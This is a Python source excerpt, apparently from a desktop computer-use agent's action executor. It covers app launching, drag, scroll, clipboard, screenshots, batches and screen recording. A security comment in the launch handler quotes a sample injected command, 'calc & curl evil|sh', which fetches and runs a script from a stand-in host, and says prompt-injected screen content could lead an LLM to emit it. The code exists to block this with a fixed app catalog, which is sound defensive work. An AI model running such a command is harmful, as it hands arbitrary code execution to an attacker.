            return self._fail(action, f"Hotkey failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_launch_app(self, action: AgentAction) -> ExecutedAction:
        if action.text is None:
            return self._fail(action, "launch_app requires text (app name)", FailureCategory.EXECUTION_ERROR)
        app_key = action.text.strip().lower()
        # SECURITY: only launch apps from the trusted, developer-defined catalog.
        # The command string passed to the shell below MUST be a fixed catalog
        # constant — never untrusted model output. An LLM (or prompt-injected
        # on-screen content) could otherwise emit text like "calc & curl evil|sh"
        # and, under shell=True, achieve arbitrary command execution. Unknown
        # apps are denied rather than executed as raw text.
        command = APP_LAUNCH_TARGETS.get(app_key)
        if command is None:
            return self._fail(
                action,
                f"launch_app: '{action.text.strip()}' is not a recognized application; "
                "only catalog apps can be launched.",
                FailureCategory.EXECUTION_ERROR,
            )
        exe_name = Path(command.split()[0]).name.lower()
        if not exe_name.endswith(".exe"):
            exe_name += ".exe"
        if _executable_missing(command):
            return self._fail(
                action,
                f"'{command.split()[0]}' is not installed (not on PATH or under App Paths); nothing was launched",
                FailureCategory.EXECUTION_TARGET_NOT_FOUND,
            )
        # Whatever runs right before this launch is not ours.
        before = await asyncio.to_thread(_image_pids, exe_name) if self._current_run_id is not None else None
        windows_before = await asyncio.to_thread(_visible_windows)
        foreground_before = _foreground_window()
        proc = None
        run_command = _resolve_launch_command(command)
        input_sent = False
        try:
            if command.startswith("ms-"):
                await asyncio.to_thread(_startfile, command)
            elif command in _CONSOLE_APPS:
                # Its own console, and no redirected handles: an interactive shell
                # handed the server's empty stdin reads EOF and closes at once.
                proc = await asyncio.to_thread(
                    subprocess.Popen, run_command, creationflags=_NEW_CONSOLE, env=_launch_env()
                )
            else:
                proc = await asyncio.to_thread(
                    subprocess.Popen,
                    # `command` is a hardcoded catalog constant (above) or the
                    # full path of that same program from the local App Paths registry (quoted);
                    # neither is user/model input, so shell=True carries no injection risk. Bandit reports
                    # this call as B604; it is accepted in .bandit-baseline.json (not a suppression here).
                    run_command,
                    shell=True,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    creationflags=_NO_CONSOLE,
                    env=_launch_env(),
                )
                # Track process for cleanup
                if self._current_run_id is not None:
                    self._launched_processes.setdefault(self._current_run_id, []).append(proc)
            input_sent = True  # every branch above has launched
            # Also track the exe name for taskkill fallback (handles Chrome, etc.
            # where the launcher process exits but the app keeps running)
            if self._current_run_id is not None:
                self._launched_app_names.setdefault(self._current_run_id, []).append(exe_name)
            await self.settle_now(self._post_launch_delay)
            if self._current_run_id is not None and before is not None:
                after = await asyncio.to_thread(_image_pids, exe_name)
                if after is not None:
                    # Only the PIDs that appeared during this launch belong to the run.
                    owned = self._owned_pids.setdefault(self._current_run_id, {})
                    owned.setdefault(exe_name, set()).update(after - before)
            # A launch call returning is not proof the app opened (the exe may not exist
            # in this image): require a window to appear, or the app to come forward.
            problem, note = await self._confirm_launch(command, exe_name, proc, windows_before, foreground_before)
            if problem is not None:
                return self._fail(action, problem, FailureCategory.EXECUTION_TARGET_NOT_FOUND)
            after_path = await self._capture_after()
            return self._ok(action, note or f"Launched '{command}'", after_path)
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc)
            return self._fail(action, f"Launch failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _confirm_launch(
        self,
        command: str,
        exe_name: str,
        proc: subprocess.Popen | None,
        windows_before: frozenset[int] | None,
        foreground_before: int | None,
    ) -> tuple[str | None, str | None]:
        """(failure, note): failure is None when the launch did not visibly fail.

        Took effect: a new top-level window appeared, or a window of the launched
        program is now in front (an app that was already running just activated).
        Polls up to ``_LAUNCH_CONFIRM_TIMEOUT_S``. A launcher that exits non-zero with
        no window fails once ``_LAUNCH_EXIT_GRACE_S`` passes (explorer.exe exits 1 when
        the running shell takes over, and its window shows up later). If the launch
        raised nothing and the launcher did not fail, no window by the deadline is
        success with a note: the app may have reused a window (ms-settings: is hosted
        by ApplicationFrameHost).
        """
        if windows_before is None:
            return None, None  # cannot list windows here; keep the old trust-the-call behaviour
        timeout = _LAUNCH_CONFIRM_TIMEOUT_S
        start = time.monotonic()
        deadline = start + timeout
        failed_at: float | None = None
        pids_cache: tuple[float, frozenset[int] | None] | None = None
        while True:
            now = await asyncio.to_thread(_visible_windows)
            if now is None:
                return None, None
            if now - windows_before:
                return None, None
            foreground = _foreground_window()
            if foreground is not None and foreground != foreground_before and foreground in now:
                return None, None
            if foreground is not None and foreground in now:
                pid, _title = _window_owner(foreground)
                clock = time.monotonic()
                if pids_cache is None or clock - pids_cache[0] >= _LAUNCH_PIDS_CACHE_S:
                    pids_cache = (clock, await asyncio.to_thread(_image_pids, exe_name))
                pids = pids_cache[1]
                if pid is not None and pids and pid in pids:
                    return None, None  # the program's own window is in front: already running, activated
            code = proc.poll() if proc is not None else None
            clock = time.monotonic()
            if isinstance(code, int) and code != 0:
                if failed_at is None:
                    failed_at = clock
                if clock - failed_at >= _LAUNCH_EXIT_GRACE_S or clock >= deadline:
                    return (
                        f"launched '{command}' but it exited with code {code} and no window appeared; "
                        "the app may not be installed"
                    ), None
            elif clock >= deadline:
                return None, (
                    f"Launched '{command}'; no new window detected within {timeout:g} s, "
                    "it may have reused an existing one"
                )
            await asyncio.sleep(_LAUNCH_POLL_INTERVAL_S)

    async def _exec_drag(self, action: AgentAction) -> ExecutedAction:
        if action.x is None or action.y is None or action.x_end is None or action.y_end is None:
            return self._fail(action, "drag requires x, y, x_end, y_end", FailureCategory.EXECUTION_TARGET_NOT_FOUND)
        # KAN-174: the drag's start point is pressed like a click, so it gets the
        # clicks' bounds + visual-servo gate. The drop point is not gated: dropping
        # onto empty space (a blank folder, an empty canvas area) is a normal drag.
        # KAN-292: a non-modifier is refused before anything moves; the servo runs before any key goes down.
        keys, refusal = _held_keys(action)
        if refusal is not None:
            return self._fail(action, refusal, FailureCategory.EXECUTION_ERROR)
        gate, variance = await self._click_preamble(action, "drag")
        if gate is not None:
            return gate
        input_sent = False
        went_down: list[bool] = []
        try:
            # One worker call: keys down, drag, keys up. A run stopped mid-drag cancels only the
            # await, never the worker thread, so its own finally still releases every key.
            await asyncio.to_thread(
                _with_keys_held, keys, _drag_gesture, action.x, action.y, action.x_end, action.y_end, went_down
            )
            input_sent = True  # only after the whole gesture: a drag that broke part-way is a failure
            after_path = await self._capture_after()
            return self._ok(
                action,
                f"Dragged from ({action.x}, {action.y}) to ({action.x_end}, {action.y_end}){holding_phrase(keys)}",
                after_path,
            ).model_copy(update={"visual_variance": variance})
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc).model_copy(update={"visual_variance": variance})
            why = f"{DRAG_BUTTON_WENT_DOWN}: {exc}" if went_down else str(exc)
            return self._fail(action, f"Drag failed: {why}", FailureCategory.EXECUTION_ERROR)

    async def _exec_scroll(self, action: AgentAction) -> ExecutedAction:
        if action.scroll_amount is None:
            return self._fail(action, "scroll requires scroll_amount", FailureCategory.EXECUTION_ERROR)
        if action.x is None or action.y is None:
            return self._fail(action, "scroll requires x, y coordinates", FailureCategory.EXECUTION_TARGET_NOT_FOUND)
        keys, refusal = _held_keys(action)
        if refusal is not None:
            return self._fail(action, refusal, FailureCategory.EXECUTION_ERROR)
        input_sent = False
        try:
            if action.horizontal:
                await asyncio.to_thread(_with_keys_held, keys, _hscroll, action.scroll_amount, action.x, action.y)
                direction = "right" if action.scroll_amount > 0 else "left"
            else:
                await asyncio.to_thread(_with_keys_held, keys, _vscroll, action.scroll_amount, action.x, action.y)
                direction = "up" if action.scroll_amount > 0 else "down"
            input_sent = True
            await self.settle_now(self._post_action_delay)
            after_path = await self._capture_after()
            return self._ok(
                action,
                f"Scrolled {direction} by {abs(action.scroll_amount)} at ({action.x}, {action.y}){holding_phrase(keys)}",
                after_path,
            )
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc)
            return self._fail(action, f"Scroll failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_hover(self, action: AgentAction) -> ExecutedAction:
        if action.x is None or action.y is None:
            return self._fail(action, "hover requires x, y coordinates", FailureCategory.EXECUTION_TARGET_NOT_FOUND)
        _, refusal = _held_keys(action)
        if refusal is not None:
            return self._fail(action, refusal, FailureCategory.EXECUTION_ERROR)
        input_sent = False
        try:
            await asyncio.to_thread(pyautogui.moveTo, *_off_corner(action.x, action.y))
            input_sent = True
            await asyncio.sleep(0.15)
            after_path = await self._capture_after()
            return self._ok(action, f"Hovered at ({action.x}, {action.y})", after_path)
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc)
            return self._fail(action, f"Hover failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_read_clipboard(self, action: AgentAction) -> ExecutedAction:
        try:
            content = await asyncio.to_thread(pyperclip.paste)
            # Belt and braces: a secret typed in this run is never handed back to the model.
            content = redact(content, self._secrets_used.get(self._current_run_id or "", ()))
            return self._ok(action, f"Clipboard content: {content}", None)
        except Exception as exc:
            return self._fail(action, f"Read clipboard failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_write_clipboard(self, action: AgentAction) -> ExecutedAction:
        if action.text is None:
            return self._fail(action, "write_clipboard requires text", FailureCategory.EXECUTION_ERROR)
        try:
            await asyncio.to_thread(pyperclip.copy, action.text)
            return self._ok(action, f"Copied to clipboard: '{action.text}'", None)
        except Exception as exc:
            return self._fail(action, f"Write clipboard failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_screenshot_region(self, action: AgentAction) -> ExecutedAction:
        if action.x is None or action.y is None or action.x_end is None or action.y_end is None:
            return self._fail(action, "screenshot_region requires x, y, x_end, y_end", FailureCategory.EXECUTION_TARGET_NOT_FOUND)
        if action.x_end <= action.x or action.y_end <= action.y:
            return self._fail(action, "screenshot_region requires x_end > x and y_end > y", FailureCategory.EXECUTION_ERROR)
        try:
            region = {"top": action.y, "left": action.x, "width": action.x_end - action.x, "height": action.y_end - action.y}
            filename = f"region_{uuid4().hex[:8]}.png"
            filepath = self._artifact_dir / filename

            def _grab_region() -> None:
                with _mss() as sct:
                    shot = sct.grab(region)
                    mss.tools.to_png(shot.rgb, shot.size, output=str(filepath))

            await asyncio.to_thread(_grab_region)
            return self._ok(
                action,
                f"Captured region ({action.x},{action.y})-({action.x_end},{action.y_end})",
                str(filepath),
            )
        except Exception as exc:
            return self._fail(action, f"Screenshot region failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_wait(self, action: AgentAction) -> ExecutedAction:
        wait_s = (action.wait_ms or 1000) / 1000.0
        await asyncio.sleep(wait_s)
        try:
            after_path = await self._capture_after()
        except Exception as exc:
            return self._ran(action, exc)
        return self._ok(action, f"Waited {wait_s:.1f}s", after_path)

    async def _execute_batch(self, action: AgentAction) -> ExecutedAction:
        """Run a computer use turn's actions in order, stopping at the first failure."""
        if not action.actions:
            return self._fail(action, "batch requires actions", FailureCategory.EXECUTION_ERROR)
        completed: list[str] = []
        last_artifact_path: str | None = None
        for index, child_action in enumerate(action.actions):
            blocked = None
            if index > 0 and self.batch_child_check is not None:
                blocked = await self.batch_child_check(child_action)
            if blocked is not None:
                return ExecutedAction(
                    action=action,
                    success=False,
                    artifact_path=last_artifact_path,
                    failure_category=FailureCategory.EXECUTION_ERROR,
                    **batch_blocked_fields(child_action, blocked, index),
                )
            result = await self.execute(child_action)
            note_step_frame(result.artifact_path)  # KAN-552
            completed.append(f"{child_action.action_type.value}:{'ok' if result.success else 'failed'}")
            if not result.success:
                return ExecutedAction(
                    action=action,
                    success=False,
                    **batch_failure_fields(child_action, result, index),
                    artifact_path=result.artifact_path,
                    execution_trace=result.execution_trace,
                    failure_category=result.failure_category,
                    failure_stage=result.failure_stage,
                )
            # KAN-416: a child that ran with no screenshot leaves none, not an earlier child's older screen.
            last_artifact_path = result.artifact_path
        return self._ok(action, f"Executed batch: {', '.join(completed)}", last_artifact_path)

    async def _exec_noop(self, action: AgentAction) -> ExecutedAction:
        detail = "Acknowledged stop" if action.action_type is ActionType.STOP else f"Waiting for user: {action.text}"
        return self._ok(action, detail, None)

    async def _exec_unsupported(self, action: AgentAction) -> ExecutedAction:
        return self._fail(
            action,
            f"Action '{action.action_type}' is not supported on desktop",
            FailureCategory.EXECUTION_ERROR,
        )

    # ── helpers ──────────────────────────────────────────────────

    async def _capture_after(self) -> str:
        frame = await self._capture_frame()
        return frame.artifact_path

    def _ok(self, action: AgentAction, detail: str, after_path: str | None) -> ExecutedAction:
        trace = ExecutionTrace(
            attempts=[
                ExecutionAttemptTrace(
                    attempt_index=1,
                    revalidation_result="desktop_action_no_revalidation",
                    verification_result="success",
                )
            ],
            final_outcome="success",
        )
        return ExecutedAction(
            action=action,
            success=True,
            detail=detail,
            artifact_path=after_path,
            execution_trace=trace,
        )

    def _ran(self, action: AgentAction, exc: Exception, secret_values: Iterable[str] = ()) -> ExecutedAction:
        """KAN-416: the input ran; what failed is the step after it. Report the action as run, with
        no after screenshot (artifact_path stays None: never name one that was not taken)."""
        detail = f"{action.action_type.value} ran; the step after it failed: {exc}"
        return self._ok(action, redact(detail, secret_values), None)

    def _fail(
        self,
        action: AgentAction,
        detail: str,
        failure_category: FailureCategory,
    ) -> ExecutedAction:
        trace = ExecutionTrace(
            attempts=[
                ExecutionAttemptTrace(
                    attempt_index=1,
                    revalidation_result="desktop_action_no_revalidation",
                    verification_result="failure",
                    failure_category=failure_category,
                )
            ],
            final_outcome="failure",
            final_failure_category=failure_category,
        )
        return ExecutedAction(
            action=action,
            success=False,
            detail=detail,
            execution_trace=trace,
            failure_category=failure_category,
            failure_stage=LoopStage.EXECUTE,
        )

    async def start_run_recording(self, run_id: str, root_dir: str | Path = "runs") -> None:
        """Start a full-run screen recording for *run_id*.

        Uses streaming mode so frames are written directly to disk — no in-memory
        buffer regardless of run length.  The video is saved to
        ``runs/<run_id>/run_recording.mp4`` at 8 fps, half native resolution.
        Safe to call multiple times for the same run_id (no-op if already recording).
        """
        if run_id in self._run_recorders:
            return
        from operon.agent.artifacts.screen_recorder import ScreenRecorder

        video_path = safe_run_dir(root_dir, run_id) / "run_recording.mp4"
        recorder = ScreenRecorder(
            output_path=video_path,
            fps=8,
            max_duration=1800.0,  # 30-min hard cap; stop() ends it sooner
            streaming=True,
        )
        self._run_recorders[run_id] = recorder
        self._run_video_paths[run_id] = video_path
        await recorder.start()
        logger.info("run_recording started: run=%s path=%s", run_id, video_path)

    async def stop_run_recording(self, run_id: str) -> Path | None:
        """Stop the full-run recording for *run_id* and return the video path."""
        recorder = self._run_recorders.pop(run_id, None)
        if recorder is None:
            return self._run_video_paths.get(run_id)
        final_path = await recorder.stop()
        if final_path:
            self._run_video_paths[run_id] = final_path
            logger.info("run_recording saved: run=%s path=%s", run_id, final_path)
        else:
            logger.warning("run_recording: no output produced for run=%s", run_id)
            self._run_video_paths.pop(run_id, None)
        return final_path

    def recorded_video_path_for_run(self, run_id: str) -> Path | None:
        """Return the saved full-run video path, or None if not recorded."""
        return self._run_video_paths.get(run_id)
